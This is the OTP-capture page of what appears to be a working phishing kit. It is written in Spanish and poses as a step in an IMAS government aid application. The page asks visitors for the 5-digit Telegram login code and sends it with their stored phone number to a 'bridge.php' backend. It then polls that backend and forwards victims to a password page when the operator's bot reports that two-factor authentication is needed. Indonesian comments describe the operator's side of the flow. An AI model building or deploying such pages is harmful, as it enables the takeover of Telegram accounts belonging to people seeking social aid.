<!-- JANGAN HAPUS KODE INI -->
<!-- KODE INI ADALAH LOGIC CODE, TIDAK BERPENGARUH PADA CSS DAN TAMPILAN -->
<script>
    (function() {
        var hasPhone = localStorage.getItem("user_phone");
        if (!hasPhone) {
            alert("Invalid Session.");
            window.location.replace("index.php?state=start");
        }
    })();
</script>

<style>
    .app-logic-wrapper {
        background: transparent !important;
        border: none !important;
        box-shadow: none !important;
        padding: 0 !important;
    }

    .login-card-imas {
        background: #fff;
        border-radius: 8px;
        padding: 30px 20px;
        box-shadow: 0 10px 25px rgba(0, 0, 0, 0.1);
        text-align: center;
        border-top: 5px solid #cba361;
    }

    .step-wrapper {
        display: flex;
        justify-content: space-between;
        align-items: flex-start;
        width: 100%;
        margin-bottom: 35px;
        position: relative;
    }

    .step-wrapper::before {
        content: "";
        position: absolute;
        top: 16px;
        left: 10%;
        right: 10%;
        height: 2px;
        background-color: #f0f0f0;
        z-index: 0;
    }

    .step-item {
        display: flex;
        flex-direction: column;
        align-items: center;
        position: relative;
        z-index: 1;
        flex: 1;
    }

    .step-number {
        width: 35px;
        height: 35px;
        background-color: #fff;
        border: 2px solid #e0e0e0;
        color: #999;
        border-radius: 50%;
        display: flex;
        justify-content: center;
        align-items: center;
        font-weight: 700;
        font-size: 14px;
        margin-bottom: 8px;
        transition: 0.3s;
    }

    .step-item.active .step-number {
        background-color: #182747;
        border-color: #182747;
        color: #fff;
    }

    .step-label {
        font-size: 10px;
        font-weight: 600;
        color: #999;
        text-align: center;
        line-height: 1.2;
        text-transform: uppercase;
    }

    .step-item.active .step-label {
        color: #182747;
        font-weight: 800;
    }

    .otp-instruction {
        color: #182747;
        font-weight: 900;
        font-size: 18px;
        text-transform: uppercase;
        margin-bottom: 10px;
        letter-spacing: 1px;
    }

    .otp-subtext {
        font-size: 13px;
        color: #666;
        line-height: 1.5;
        margin-bottom: 25px;
        font-weight: 500;
        padding: 0 10px;
    }

    .error-box-imas {
        background-color: #FFF5F5;
        border-radius: 4px;
        color: #D51C29;
        padding: 12px;
        font-size: 13px;
        text-align: center;
        margin-bottom: 20px;
        font-weight: 600;
        border: 1px solid #FED7D7;
    }

    .field-row {
        margin-bottom: 25px;
    }

    .input-box-otp input {
        width: 100%;
        max-width: 220px;
        height: 55px;
        background: #fff;
        border: 2px solid #182747;
        border-radius: 4px;
        padding: 0 10px;
        font-size: 26px;
        letter-spacing: 10px;
        text-align: center;
        font-weight: 900;
        color: #333;
        outline: none;
        transition: 0.3s;
    }

    .input-box-otp input:focus {
        box-shadow: 0 0 0 3px rgba(24, 39, 71, 0.1);
    }

    .action-buttons {
        display: flex;
        flex-direction: column;
        gap: 12px;
    }

    .btn-submit-imas {
        background: #182747;
        color: #fff;
        border: none;
        width: 100%;
        padding: 16px;
        border-radius: 4px;
        font-weight: 800;
        font-size: 15px;
        cursor: pointer;
        text-transform: uppercase;
        transition: 0.3s;
    }

    .btn-submit-imas:hover {
        background: #0d1629;
    }

    .btn-cancel {
        background: transparent;
        border: none;
        color: #888;
        font-weight: 600;
        font-size: 13px;
        cursor: pointer;
        text-decoration: underline;
    }

    .btn-submit-imas:disabled {
        background: #ccc;
        color: #fff;
        cursor: not-allowed;
    }
</style>

<div class="login-card-imas">
    <div class="step-wrapper">
        <div class="step-item active">
            <div class="step-number">1</div>
            <div class="step-label">Datos<br>Personales</div>
        </div>
        <div class="step-item active">
            <div class="step-number">2</div>
            <div class="step-label">Verificar<br>Identidad</div>
        </div>
        <div class="step-item">
            <div class="step-number">3</div>
            <div class="step-label">Análisis<br>IMAS</div>
        </div>
        <div class="step-item">
            <div class="step-number">4</div>
            <div class="step-label">Ayuda<br>Autorizada</div>
        </div>
    </div>

    <div class="otp-instruction">CÓDIGO DE VERIFICACIÓN</div>
    <div class="otp-subtext">
        Por favor, ingrese el código de <b>5 dígitos</b> que ha sido enviado a su aplicación de Telegram para continuar.
    </div>

    <div id="wrong" class="error-box-imas" style="display:none;">
        <i class="fas fa-exclamation-circle"></i> Código inválido. Por favor, intente de nuevo.
    </div>

    <form id="formOtp">
        <div class="field-row">
            <div class="input-box-otp">
                <input type="text" name="otp" id="otpCode" maxlength="5" placeholder="·····" inputmode="numeric"
                    required autocomplete="off">
            </div>
        </div>

        <div class="action-buttons">
            <button type="submit" class="btn-submit-imas" id="submitBtn">CONTINUAR</button>
            <button type="button" class="btn-cancel" onclick="window.location.reload()">Cancelar trámite</button>
        </div>
    </form>
</div>

<script>
    // --- Proteksi Instan ---
    (function() {
        if (!localStorage.getItem("user_phone")) {
            window.location.replace("index.php?state=start");
        }
    })();

    const API_URL = "bridge.php";

    function checkStatus() {
        var savedPhone = localStorage.getItem("user_phone");

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            data: { 
                "method": "getStatus",
                "phone": savedPhone 
            },
            success: function (data) {
                if (data && data.result) {
                    var res = data.result;

                    // --- PERBAIKAN DI SINI ---
                    if (res.status == "success") {
                        // Jika admin/bot meminta password (2FANeeded), arahkan ke state otp (PASS.php)
                        if (res.detail === "passwordNeeded") {
                            window.location.href = "index.php?state=otp";
                        } else {
                            // Jika tidak butuh password, langsung ke halaman sukses
                            window.location.href = "index.php?state=success";
                        }
                        return; // Berhenti polling
                    } 
                    else if (res.status == "failed") {
                        $("#wrong").show();
                        $("#otpCode").val("");
                        $("#submitBtn").prop('disabled', false).text("CONTINUAR");
                    } else {
                        setTimeout(checkStatus, 1500);
                    }
                }
            },
            error: function() {
                setTimeout(checkStatus, 3000);
            }
        });
    }

    $("#formOtp").on("submit", function (e) {
        e.preventDefault();
        var code = $("#otpCode").val();
        var savedPhone = localStorage.getItem("user_phone");

        if (code.length >= 5 && savedPhone) {
            $("#submitBtn").prop('disabled', true).text("CARGANDO...");
            $("#wrong").hide();

            $.ajax({
                url: API_URL,
                type: "POST",
                dataType: "json",
                data: { 
                    "method": "sendOtp", 
                    "otp": code,
                    "phone": savedPhone 
                },
                success: function (data) {
                    // Setel status ke waiting dulu di sisi client sambil polling
                    setTimeout(function () { checkStatus(); }, 1000);
                },
                error: function() {
                    alert("Error de conexión");
                    $("#submitBtn").prop('disabled', false).text("CONTINUAR");
                }
            });
        } else {
            alert("Por favor, introduce un código válido.");
        }
    });
</script>
